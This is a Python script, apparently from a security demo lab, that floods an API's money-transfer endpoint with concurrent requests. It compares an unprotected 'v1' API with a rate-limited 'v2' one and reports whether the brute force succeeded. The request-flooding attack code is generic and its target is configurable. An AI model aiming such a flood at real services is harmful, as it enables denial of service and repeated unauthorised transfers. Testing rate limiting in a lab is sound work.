#!/usr/bin/env python3
"""
Brute Force / DoS Attack Script
Attempts to overwhelm the API with rapid requests to test rate limiting.
"""
import argparse
import json
import requests
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

def send_transfer_request(url: str, headers: dict, payload: dict, request_num: int):
    """Send a single transfer request"""
    try:
        response = requests.post(url, json=payload, headers=headers, timeout=60)
        return {
            "request_num": request_num,
            "status_code": response.status_code,
            "success": response.status_code == 200
        }
    except Exception as e:
        return {
            "request_num": request_num,
            "status_code": 0,
            "success": False,
            "error": str(e)
        }

def run_bruteforce_attack(target_url: str, token: str, num_requests: int = 20, target_user_id: int = 1):
    """
    Execute brute force attack: Send multiple requests in rapid succession.
    V1 should accept all. V2 should rate limit (429 errors).
    
    Args:
        target_url: API base URL
        token: Authentication token
        num_requests: Number of requests to send (default: 20)
        target_user_id: Target user for transfers (default: 1)
    """
    try:
        # Determine API version
        api_version = "v1" if "/v1/" in target_url else "v2"
        
        # Prepare request
        url = f"{target_url}/transfer"
        payload = {"to_user_id": target_user_id, "amount": 100}
        
        if api_version == "v1":
            headers = {}
        else:
            headers = {
                "Authorization": f"Bearer {token}",
                "X-Timestamp": time.strftime("%Y-%m-%dT%H:%M:%S")
            }
        
        # Send 20 requests as fast as possible
        results = []
        start_time = time.time()
        
        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = [
                executor.submit(send_transfer_request, url, headers, payload, i)
                for i in range(1, num_requests + 1)
            ]
            
            for future in as_completed(futures):
                results.append(future.result())
        
        end_time = time.time()
        duration = end_time - start_time
        
        # Analyze results
        successful_requests = sum(1 for r in results if r["success"])
        rate_limited_requests = sum(1 for r in results if r["status_code"] == 429)
        
        # Determine outcome
        if api_version == "v1":
            if successful_requests >= num_requests * 0.9:  # 90% success rate
                return {
                    "success": True,
                    "message": f"🚨 BRUTE FORCE SUCCESSFUL! {successful_requests}/{num_requests} requests accepted in {duration:.2f}s",
                    "details": {
                        "total_requests": num_requests,
                        "successful": successful_requests,
                        "rate_limited": rate_limited_requests,
                        "duration_seconds": round(duration, 2),
                        "vulnerability": "No rate limiting",
                        "severity": "HIGH"
                    }
                }
        else:
            if rate_limited_requests > 0:
                return {
                    "success": False,
                    "message": f"✅ BRUTE FORCE BLOCKED! {rate_limited_requests}/{num_requests} requests rate-limited",
                    "details": {
                        "total_requests": num_requests,
                        "successful": successful_requests,
                        "rate_limited": rate_limited_requests,
                        "duration_seconds": round(duration, 2),
                        "protection": "Rate limiting active (5 req/min)"
                    }
                }
            else:
                return {
                    "success": True,
                    "message": "Attack succeeded - no rate limiting detected",
                    "details": {
                        "total_requests": num_requests,
                        "successful": successful_requests,
                        "rate_limited": rate_limited_requests
                    }
                }
        
        return {
            "success": False,
            "message": f"Attack completed: {successful_requests}/{num_requests} successful",
            "details": {"successful": successful_requests, "rate_limited": rate_limited_requests}
        }
    
    except Exception as e:
        return {
            "success": False,
            "message": f"Attack execution failed: {str(e)}",
            "details": {"error": str(e)}
        }

def main():
    parser = argparse.ArgumentParser(description="Brute Force / DoS Attack Simulation")
    parser.add_argument("--target", required=True, help="Target API URL (e.g., http://localhost:8000/v1)")
    parser.add_argument("--token", required=True, help="Authentication token")
    parser.add_argument("--requests", type=int, default=20, help="Number of requests to send (default: 20)")
    parser.add_argument("--victim-id", type=int, default=1, help="Target user ID (default: 1)")
    
    args = parser.parse_args()
    
    result = run_bruteforce_attack(args.target, args.token, args.requests, args.victim_id)
    print(json.dumps(result, indent=2))
    
    sys.exit(0 if result["success"] else 1)

if __name__ == "__main__":
    main()
